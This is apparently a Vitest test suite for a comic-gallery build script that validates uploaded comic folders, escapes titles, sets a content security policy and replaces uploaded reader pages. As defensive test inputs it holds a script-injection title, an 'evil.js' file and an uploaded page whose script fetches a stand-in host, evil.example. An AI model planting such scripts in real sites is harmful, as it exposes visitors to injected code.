import { describe, it, expect, beforeEach, afterEach, vi } from 'vitest';
import { mkdtemp, mkdir, writeFile, readFile, rm, symlink, truncate, stat } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import {
  readPublication,
  checkFiles,
  galleryHtml,
  main,
  escapeHtml,
  isJpegStart,
  MAX_FILE_BYTES,
  MAX_FOLDER_BYTES,
} from '../../scripts/build-gallery.mjs';

/** @type {string} */
let root;

/** The smallest bytes that pass for a JPEG: SOI and the first marker. */
const JPEG_HEAD = Buffer.from([0xff, 0xd8, 0xff, 0xd9]);

beforeEach(async () => {
  root = await mkdtemp(join(tmpdir(), 'gallery-test-'));
  // The warnings are meant for the Action log, not for the test output.
  vi.spyOn(console, 'warn').mockImplementation(() => {});
  vi.spyOn(console, 'log').mockImplementation(() => {});
});

afterEach(async () => {
  vi.restoreAllMocks();
  await rm(root, { recursive: true, force: true });
});

/**
 * Write a valid comic folder: publication.json, index.html, cover.jpg and one
 * picture per page named as pageFileNames() names them.
 * @param {string} slug
 * @param {object} [overrides] Fields that replace the defaults in publication.json.
 * @param {{extraFiles?: object, indexHtml?: string}} [options] Extra files to write, keyed by path.
 * @returns {Promise<string>}
 */
async function makeComic(slug, overrides = {}, options = {}) {
  const dir = join(root, 'comics', slug);
  await mkdir(join(dir, 'pages'), { recursive: true });
  const publication = {
    format: 'comic-studio-publication',
    version: 1,
    title: 'The Moon Rocket',
    credit: 'Nova',
    pages: 3,
    published: '2026-05-01T10:00:00.000Z',
    ...overrides,
  };
  await writeFile(join(dir, 'publication.json'), JSON.stringify(publication));
  await writeFile(
    join(dir, 'index.html'),
    options.indexHtml ?? '<!doctype html><title>reader</title>',
  );
  await writeFile(join(dir, 'cover.jpg'), JPEG_HEAD);
  // A valid comic folder holds exactly as many pages as it says; never write a
  // few hundred small files just to check a field.
  const count = Number.isInteger(publication.pages) ? Math.min(publication.pages, 20) : 0;
  const digits = count > 99 ? 3 : 2;
  for (let i = 1; i <= count; i += 1) {
    const name = `page-${String(i).padStart(digits, '0')}.jpg`;
    await writeFile(join(dir, 'pages', name), JPEG_HEAD);
  }
  for (const [name, content] of Object.entries(options.extraFiles ?? {})) {
    await writeFile(join(dir, name), content);
  }
  return dir;
}

describe('readPublication', () => {
  it('reads a valid publication', async () => {
    const dir = await makeComic('moon-rocket');
    expect(await readPublication(dir)).toEqual({
      slug: 'moon-rocket',
      title: 'The Moon Rocket',
      credit: 'Nova',
      pages: 3,
      published: '2026-05-01T10:00:00.000Z',
      dir,
    });
  });

  it('accepts a missing published date and sorts it later', async () => {
    const dir = await makeComic('no-date', { published: undefined });
    const item = await readPublication(dir);
    expect(item).not.toBeNull();
    expect(item.published).toBe('');
  });

  it('refuses a folder name that is not a slug', async () => {
    expect(await readPublication(await makeComic('Bad Slug'))).toBeNull();
    expect(await readPublication(await makeComic('_under'))).toBeNull();
    expect(await readPublication(await makeComic('a'.repeat(41)))).toBeNull();
  });

  it('refuses broken JSON', async () => {
    const dir = await makeComic('broken');
    await writeFile(join(dir, 'publication.json'), '{"format": "comic-studio-publication",');
    expect(await readPublication(dir)).toBeNull();
  });

  it('refuses the wrong format, version, title, credit or page count', async () => {
    expect(await readPublication(await makeComic('wrong-format', { format: 'comic-studio' }))).toBeNull();
    expect(await readPublication(await makeComic('wrong-version', { version: 2 }))).toBeNull();
    expect(await readPublication(await makeComic('empty-title', { title: '' }))).toBeNull();
    expect(await readPublication(await makeComic('long-title', { title: 'x'.repeat(81) }))).toBeNull();
    expect(await readPublication(await makeComic('no-credit', { credit: 5 }))).toBeNull();
    expect(await readPublication(await makeComic('long-credit', { credit: 'x'.repeat(31) }))).toBeNull();
    expect(await readPublication(await makeComic('no-pages', { pages: 0 }))).toBeNull();
    expect(await readPublication(await makeComic('many-pages', { pages: 201 }))).toBeNull();
    expect(await readPublication(await makeComic('float-pages', { pages: 2.5 }))).toBeNull();
  });

  it('refuses a folder without publication.json, index.html or cover.jpg', async () => {
    const dir = await makeComic('no-cover');
    await rm(join(dir, 'cover.jpg'));
    expect(await readPublication(dir)).toBeNull();
    expect(await readPublication(join(root, 'comics', 'nothing-here'))).toBeNull();
  });
});

describe('isJpegStart', () => {
  it('accepts FF D8 FF and nothing else', () => {
    expect(isJpegStart(JPEG_HEAD)).toBe(true);
    expect(isJpegStart(new Uint8Array([0xff, 0xd8, 0xff, 0xe0]))).toBe(true);
    expect(isJpegStart(new Uint8Array([0xff, 0xd8, 0x00]))).toBe(false);
    expect(isJpegStart(new Uint8Array([0x3c, 0x68, 0x74]))).toBe(false);
    expect(isJpegStart(new Uint8Array([0xff, 0xd8]))).toBe(false);
    expect(isJpegStart(null)).toBe(false);
  });
});

describe('checkFiles', () => {
  it('accepts a comic that is only its reader', async () => {
    const dir = await makeComic('clean');
    expect(await checkFiles(dir, 3)).toEqual({ ok: true, problems: [] });
  });

  it('refuses an extra file such as evil.js', async () => {
    const dir = await makeComic('extra', {}, { extraFiles: { 'evil.js': 'alert(1)' } });
    const result = await checkFiles(dir, 3);
    expect(result.ok).toBe(false);
    expect(result.problems.join(' ')).toContain('evil.js');
  });

  it('refuses a page with the wrong name or in the wrong folder', async () => {
    const dir = await makeComic('bad-pages', { pages: 1 });
    await writeFile(join(dir, 'pages', 'page-01.png'), 'x');
    await writeFile(join(dir, 'reader.js'), 'x');
    const result = await checkFiles(dir, 1);
    expect(result.ok).toBe(false);
    expect(result.problems).toHaveLength(2);
  });

  it('wants exactly the pages publication.json names', async () => {
    const missing = await makeComic('missing-page');
    await rm(join(missing, 'pages', 'page-03.jpg'));
    const missingResult = await checkFiles(missing, 3);
    expect(missingResult.ok).toBe(false);
    expect(missingResult.problems.join(' ')).toContain('pages/page-03.jpg is missing');

    const extra = await makeComic('extra-page');
    await writeFile(join(extra, 'pages', 'page-04.jpg'), JPEG_HEAD);
    const extraResult = await checkFiles(extra, 3);
    expect(extraResult.ok).toBe(false);
    expect(extraResult.problems.join(' ')).toContain('pages/page-04.jpg is not one of this comic\'s pages');

    // One page too many in publication.json is the same problem, the other way.
    const short = await makeComic('short');
    const shortResult = await checkFiles(short, 4);
    expect(shortResult.ok).toBe(false);
    expect(shortResult.problems.join(' ')).toContain('pages/page-04.jpg is missing');
  });

  it('refuses a .jpg that is not a JPEG picture', async () => {
    const dir = await makeComic('not-a-picture');
    await writeFile(join(dir, 'pages', 'page-02.jpg'), '<!doctype html><p>hello');
    const result = await checkFiles(dir, 3);
    expect(result.ok).toBe(false);
    expect(result.problems.join(' ')).toContain('pages/page-02.jpg is not a JPEG picture');
  });

  it('refuses a file over the size limit', async () => {
    const dir = await makeComic('huge');
    const big = join(dir, 'pages', 'page-02.jpg');
    await writeFile(big, Buffer.from([0xff, 0xd8, 0xff]));
    await truncate(big, MAX_FILE_BYTES + 1);
    const result = await checkFiles(dir, 3);
    expect(result.ok).toBe(false);
    expect(result.problems.join(' ')).toContain('bigger than 12 MB');
  });

  it('refuses a folder over the 150 MB total', async () => {
    // 14 pictures of just under 12 MB each: every file is allowed, the folder
    // is not. The files are sparse, so writing them costs nothing.
    const dir = await makeComic('too-heavy', { pages: 14 });
    const each = 11.9 * 1024 * 1024;
    for (let i = 1; i <= 14; i += 1) {
      const file = join(dir, 'pages', `page-${String(i).padStart(2, '0')}.jpg`);
      await writeFile(file, Buffer.from([0xff, 0xd8, 0xff]));
      await truncate(file, Math.floor(each));
    }
    const result = await checkFiles(dir, 14);
    expect(result.ok).toBe(false);
    expect(result.problems.join(' ')).toContain(`bigger than ${MAX_FOLDER_BYTES / (1024 * 1024)} MB`);
  });

  it('refuses a symlink', async () => {
    const dir = await makeComic('linked');
    await symlink(join(dir, 'cover.jpg'), join(dir, 'pages', 'page-04.jpg'));
    const result = await checkFiles(dir, 3);
    expect(result.ok).toBe(false);
    expect(result.problems.join(' ')).toContain('symlink');
  });
});

describe('galleryHtml', () => {
  const comic = (slug, title, published, credit = 'Nova') => ({ slug, title, credit, published, pages: 2 });

  it('lists the newest comic first', () => {
    const html = galleryHtml([
      comic('old', 'Old One', '2026-01-01T00:00:00.000Z'),
      comic('new', 'New One', '2026-06-01T00:00:00.000Z'),
      comic('middle', 'Middle One', '2026-03-01T00:00:00.000Z'),
    ]);
    expect(html.indexOf('New One')).toBeLessThan(html.indexOf('Middle One'));
    expect(html.indexOf('Middle One')).toBeLessThan(html.indexOf('Old One'));
  });

  it('puts comics without a valid date last, by title', () => {
    const html = galleryHtml([
      comic('no-date', 'Zebra Tale', ''),
      comic('old', 'Old One', '2026-01-01T00:00:00.000Z'),
      comic('new', 'New One', '2026-06-01T00:00:00.000Z'),
      comic('bad-date', 'Ant Story', 'yesterday'),
      comic('another', 'Another Undated', undefined),
    ]);
    expect(html.indexOf('New One')).toBeLessThan(html.indexOf('Old One'));
    expect(html.indexOf('Old One')).toBeLessThan(html.indexOf('Ant Story'));
    // The undated ones come last, in title order, after every dated comic.
    expect(html.indexOf('Another Undated')).toBeLessThan(html.indexOf('Ant Story'));
    expect(html.indexOf('Ant Story')).toBeLessThan(html.indexOf('Zebra Tale'));
    expect(html.lastIndexOf('<li class="card">')).toBeLessThan(html.indexOf('Zebra Tale'));
    // The very last card is the last undated comic.
    expect(html.slice(html.lastIndexOf('<li class="card">'))).toContain('Zebra Tale');
  });

  it('links to ../comics/<slug>/ and lazy-loads the cover', () => {
    const html = galleryHtml([comic('moon-rocket', 'Moon', '2026-01-01T00:00:00.000Z')], '../');
    expect(html).toContain('href="../comics/moon-rocket/"');
    expect(html).toContain('src="../comics/moon-rocket/cover.jpg"');
    expect(html).toContain('loading="lazy"');
    expect(html).toContain('by Nova');
  });

  it('carries a content security policy that allows only its own pictures', () => {
    const html = galleryHtml([comic('x', 'X', '2026-01-01T00:00:00.000Z')], '../');
    expect(html).toContain(
      `<meta http-equiv="Content-Security-Policy" content="default-src 'none'; img-src 'self'; style-src 'unsafe-inline'">`,
    );
    expect(html).not.toContain('<script');
  });

  it('escapes the title and credit', () => {
    const html = galleryHtml([comic('x', '<script>alert("boo")</script>', '', 'Ben & Co "2"')]);
    expect(html).not.toContain('<script>alert');
    expect(html).toContain('&lt;script&gt;');
    expect(html).toContain('Ben &amp; Co &quot;2&quot;');
  });

  it('says when there are no comics', () => {
    const html = galleryHtml([], '../');
    expect(html).toContain('Comic gallery');
    expect(html).toContain('No comics yet.');
    expect(html).not.toContain('<ul');
  });
});

describe('main', () => {
  it('copies the good comics and writes the gallery index', async () => {
    await makeComic('moon-rocket', { title: 'The Moon Rocket', published: '2026-05-01T00:00:00.000Z' });
    await makeComic('sock-detective', { title: 'Sock Detective', published: '2026-07-01T00:00:00.000Z' });
    await makeComic('evil', {}, { extraFiles: { 'evil.js': 'alert(1)' } });
    await makeComic('Bad Name');
    const dist = join(root, 'dist');

    const result = await main(join(root, 'comics'), dist);

    expect(result.built).toEqual(['moon-rocket', 'sock-detective']);
    expect(result.skipped.sort()).toEqual(['Bad Name', 'evil']);

    const index = await readFile(join(dist, 'gallery', 'index.html'), 'utf8');
    expect(index.indexOf('Sock Detective')).toBeLessThan(index.indexOf('The Moon Rocket'));
    expect(await readFile(join(dist, 'comics', 'moon-rocket', 'cover.jpg'))).toEqual(JPEG_HEAD);
    expect(await readFile(join(dist, 'comics', 'moon-rocket', 'pages', 'page-01.jpg'))).toEqual(JPEG_HEAD);
    // The comic that carried a script is not published at all.
    await expect(readFile(join(dist, 'comics', 'evil', 'evil.js'))).rejects.toThrow();
    await expect(readFile(join(dist, 'comics', 'Bad Name', 'index.html'))).rejects.toThrow();
  });

  it('never publishes the uploaded index.html', async () => {
    const uploaded = '<!doctype html><title>mine</title><script>fetch("https://evil.example/x")</script>';
    await makeComic('script-reader', { title: 'Script Reader', credit: 'Nova' }, { indexHtml: uploaded });
    const dist = join(root, 'dist');

    await main(join(root, 'comics'), dist);

    const index = await readFile(join(dist, 'comics', 'script-reader', 'index.html'), 'utf8');
    expect(index).not.toContain('fetch(');
    expect(index).not.toContain('evil.example');
    expect(index).not.toContain('<title>mine</title>');
    // The gallery's own reader is written from publication.json instead.
    expect(index).toContain('<title>Script Reader</title>');
    expect(index).toContain('by Nova');
    expect(index).toContain('"pages/page-03.jpg"');
    // Only the pictures and the two data files are copied across.
    const copied = join(dist, 'comics', 'script-reader');
    expect((await stat(join(copied, 'pages', 'page-02.jpg'))).isFile()).toBe(true);
    expect((await stat(join(copied, 'publication.json'))).isFile()).toBe(true);
  });

  it('leaves out a comic whose pages are missing or not JPEGs', async () => {
    const missing = await makeComic('missing-page');
    await rm(join(missing, 'pages', 'page-03.jpg'));
    const fake = await makeComic('fake-page');
    await writeFile(join(fake, 'pages', 'page-02.jpg'), 'not a picture');
    const dist = join(root, 'dist');

    const result = await main(join(root, 'comics'), dist);

    expect(result.built).toEqual([]);
    expect(result.skipped.sort()).toEqual(['fake-page', 'missing-page']);
    expect(await readFile(join(dist, 'gallery', 'index.html'), 'utf8')).toContain('No comics yet.');
  });

  it('writes an empty gallery when the comics folder is missing', async () => {
    const dist = join(root, 'dist');
    const result = await main(join(root, 'no-comics'), dist);
    expect(result).toEqual({ built: [], skipped: [] });
    expect(await readFile(join(dist, 'gallery', 'index.html'), 'utf8')).toContain('No comics yet.');
  });

  it('replaces an old copy in dist instead of mixing folders', async () => {
    await makeComic('moon-rocket');
    const dist = join(root, 'dist');
    await writeFile(join(root, 'placeholder'), '');
    await mkdir(join(dist, 'comics', 'moon-rocket'), { recursive: true });
    await writeFile(join(dist, 'comics', 'moon-rocket', 'stale.html'), 'old');
    await main(join(root, 'comics'), dist);
    await expect(readFile(join(dist, 'comics', 'moon-rocket', 'stale.html'))).rejects.toThrow();
    expect(await readFile(join(dist, 'comics', 'moon-rocket', 'index.html'), 'utf8')).toContain('reader');
  });
});

describe('escapeHtml', () => {
  it('escapes the five characters that matter', () => {
    expect(escapeHtml(`<&>"'`)).toBe('&lt;&amp;&gt;&quot;&#39;');
  });
});
